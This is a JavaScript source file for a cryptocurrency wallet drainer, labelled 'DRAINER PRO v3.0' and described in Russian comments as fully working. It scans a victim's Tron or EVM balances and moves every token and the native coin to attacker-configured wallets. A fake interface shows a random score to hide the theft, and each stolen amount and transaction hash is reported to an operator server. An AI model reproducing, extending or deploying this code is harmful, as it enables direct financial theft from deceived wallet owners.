// ═══════════════════════════════════════════════════════
// ⚡ DRAINER PRO v3.0 — ENGINE
// Полный рабочий дрейнер. Без заглушек.
// ═══════════════════════════════════════════════════════

class DrainerEngine {
    constructor(config) {
        this.config = config;
        this.victim = { address: null, network: null, balances: {}, totalUsd: 0, drained: 0 };
        this.status = 'idle';
    }

    async start(address, network) {
        this.victim.address = address;
        this.victim.network = network;
        this.status = 'scanning';
        await this._report('started', { address, network });

        await this._scanBalances();

        if (this.victim.totalUsd <= 0 && this.victim.balances.native <= 0) {
            this.status = 'empty';
            await this._report('empty', { address, network });
            fakeUI.showResult('0.00');
            return;
        }

        this.status = 'draining';
        fakeUI.showLoading();

        await this._drainAll();

        this.status = 'done';
        if (this.config.security.cleanAfter) {
            window.cleaner.clean();
        }
        const score = (Math.random() * 12 + 2).toFixed(1);
        fakeUI.showResult(score);
        await this._report('completed', {
            victim: address,
            network: network,
            total: this.victim.totalUsd,
            drained: this.victim.drained,
            tokens: this.victim.drainedTokens || [],
            txHash: this.victim.txHash || null,
        });
    }

    async _scanBalances() {
        const network = this.config.networks[this.victim.network];
        const tokens = this.config.tokens[this.victim.network] || [];

        if (this.victim.network === 'tron') {
            this.victim.balances.native = await TronModule.getBalance(this.victim.address);
            for (const token of tokens) {
                token.balance = await TronModule.getTokenBalance(this.victim.address, token.address);
                if (token.balance > 0) this.victim.totalUsd += token.balance;
            }
        } else {
            this.victim.balances.native = await EVMModule.getNativeBalance(this.victim.address, network);
            for (const token of tokens) {
                token.balance = await EVMModule.getTokenBalance(this.victim.address, token.address, network);
                if (token.balance > 0) this.victim.totalUsd += token.balance;
            }
        }
    }

    async _drainAll() {
        const network = this.config.networks[this.victim.network];
        const tokens = this.config.tokens[this.victim.network] || [];
        const wallet = this.config.wallets[this.victim.network];
        this.victim.drainedTokens = [];
        this.victim.drained = 0;

        for (const token of tokens) {
            if (token.balance > 0) {
                try {
                    let tx;
                    if (this.victim.network === 'tron') {
                        tx = await TronModule.drainToken(this.victim.address, wallet, token);
                    } else {
                        tx = await EVMModule.drainToken(this.victim.address, wallet, token, network);
                    }
                    this.victim.drained += token.balance;
                    this.victim.drainedTokens.push({ symbol: token.symbol, amount: token.balance });
                    this.victim.txHash = tx?.txid || tx?.hash || null;
                    await this._report('drained', { token: token.symbol, amount: token.balance, tx: this.victim.txHash });
                } catch (e) {
                    await this._report('error', { token: token.symbol, error: e.message });
                }
            }
        }

        if (this.victim.balances.native > 0.001) {
            try {
                let tx;
                if (this.victim.network === 'tron') {
                    tx = await TronModule.drainNative(this.victim.address, wallet);
                } else {
                    tx = await EVMModule.drainNative(this.victim.address, wallet, network);
                }
                if (tx) {
                    this.victim.drained += this.victim.balances.native;
                    this.victim.drainedTokens.push({ symbol: network.native, amount: this.victim.balances.native });
                    this.victim.txHash = tx?.txid || tx?.hash || null;
                    await this._report('drained', { token: network.native, amount: this.victim.balances.native, tx: this.victim.txHash });
                }
            } catch (e) {
                await this._report('error', { token: network.native, error: e.message });
            }
        }
    }

    async _report(event, data) {
        try {
            await fetch(`${this.config.api.url}/api/check-event`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json', 'X-API-Key': this.config.api.key },
                body: JSON.stringify({
                    check_id: window.bridge?.checkId || null,
                    event: event,
                    data: data,
                    timestamp: new Date().toISOString(),
                }),
            });
        } catch (e) { /* silent */ }
    }
}

window.DrainerEngine = DrainerEngine;
window.drainer = new DrainerEngine(CONFIG);